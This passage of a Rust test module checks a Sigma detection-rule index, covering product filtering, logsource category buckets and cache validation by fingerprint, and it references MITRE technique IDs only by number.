            .detections
            .iter()
            .map(|d| d.rule.as_str())
            .collect();
        assert!(shown[0].starts_with("Aardvark Decoy Rule"), "{shown:?}");
        assert!(
            report.findings[0]
                .detections
                .iter()
                .all(|d| d.verdict.is_none())
        );
    }

    #[test]
    fn non_linux_rules_are_skipped() {
        let index = SigmaIndex::load_dir(&fixtures(), "linux").expect("fixtures load");
        // The Windows fixture is tagged T1057 but must not be indexed.
        assert!(index.rules_for(&["T1057".to_string()]).is_empty());
    }

    /// The two logsource predicates carve the candidate set into three disjoint
    /// buckets, and verification depends on that: a rule claimed by both would
    /// be evaluated twice, once against a record it was never asking about.
    #[test]
    fn the_logsource_predicates_never_claim_the_same_rule() {
        let rule = |category: &str| SigmaRule {
            id: "id".into(),
            title: "title".into(),
            level: "high".into(),
            category: category.into(),
            rule: None,
        };
        let classes = [EventClass::Network, EventClass::File, EventClass::Registry];

        // Each event class is matched by its own category and no other.
        for c in classes {
            let r = rule(c.sigma_category());
            assert!(r.applies_to_event_class(c));
            assert!(!r.applies_to_process_execution());
            for other in classes.iter().filter(|o| **o != c) {
                assert!(!r.applies_to_event_class(*other));
            }
        }

        // The process bucket — an explicit category and the empty one alike —
        // is never also an event bucket.
        for r in [rule("process_creation"), rule("")] {
            assert!(r.applies_to_process_execution());
            assert!(classes.iter().all(|c| !r.applies_to_event_class(*c)));
        }

        // A logsource no entry models stays in neither.
        let proxy = rule("proxy");
        assert!(!proxy.applies_to_process_execution());
        assert!(classes.iter().all(|c| !proxy.applies_to_event_class(*c)));
    }

    #[test]
    fn windows_product_selects_windows_rules() {
        let index = SigmaIndex::load_dir(&fixtures(), "windows").expect("fixtures load");
        // With the windows product, the T1057 fixture is indexed and the
        // linux-only shadow rule is not.
        assert!(!index.rules_for(&["T1057".to_string()]).is_empty());
        assert!(index.rules_for(&["T1003.008".to_string()]).is_empty());
        // The mirror of `assert_fixture_counts`: the same six files are read,
        // and only the one windows rule survives the product filter.
        assert_eq!(index.files_scanned, 6);
        assert_eq!(index.rules_indexed, 1);
    }

    #[test]
    fn cache_round_trips_and_reports_hit() {
        // Use an explicit, unique cache file so the test is hermetic.
        let cache = std::env::temp_dir().join("opseclint-test-cache-round-trip.json");
        let _ = std::fs::remove_file(&cache);

        let (fresh, from_cache) =
            load_with_cache(&fixtures(), "linux", Some(&cache)).expect("fresh load");
        assert!(!from_cache, "first load should parse, not hit cache");
        assert_fixture_counts(&fresh);
        assert!(cache.exists(), "cache file should have been written");

        let (cached, from_cache) =
            load_with_cache(&fixtures(), "linux", Some(&cache)).expect("cached load");
        assert!(from_cache, "second load should hit the cache");
        // Same content served from cache — both counts, since the cache
        // carries `files_scanned` too and nothing else proves it round-trips.
        assert_eq!(cached.rules_indexed, fresh.rules_indexed);
        assert_eq!(cached.files_scanned, fresh.files_scanned);
        assert!(!cached.rules_for(&["T1003.008".to_string()]).is_empty());

        let _ = std::fs::remove_file(&cache);
    }

    #[test]
    fn stale_cache_is_rejected_by_fingerprint() {
        let cache = std::env::temp_dir().join("opseclint-test-cache-stale.json");
        // A cache with a wrong fingerprint must be ignored (re-parsed).
        let bogus = SigmaCache {
            version: CACHE_VERSION,
            product: "linux".to_string(),
            fingerprint: 0,
            files_scanned: 0,
            rules_indexed: 999,
            by_technique: HashMap::new(),
        };
        std::fs::write(&cache, serde_json::to_string(&bogus).unwrap()).unwrap();

        let (index, from_cache) =
            load_with_cache(&fixtures(), "linux", Some(&cache)).expect("load");
        assert!(!from_cache, "fingerprint mismatch must not be a cache hit");
        // A real parse, not the bogus 999.
        assert_fixture_counts(&index);

        let _ = std::fs::remove_file(&cache);
    }
}
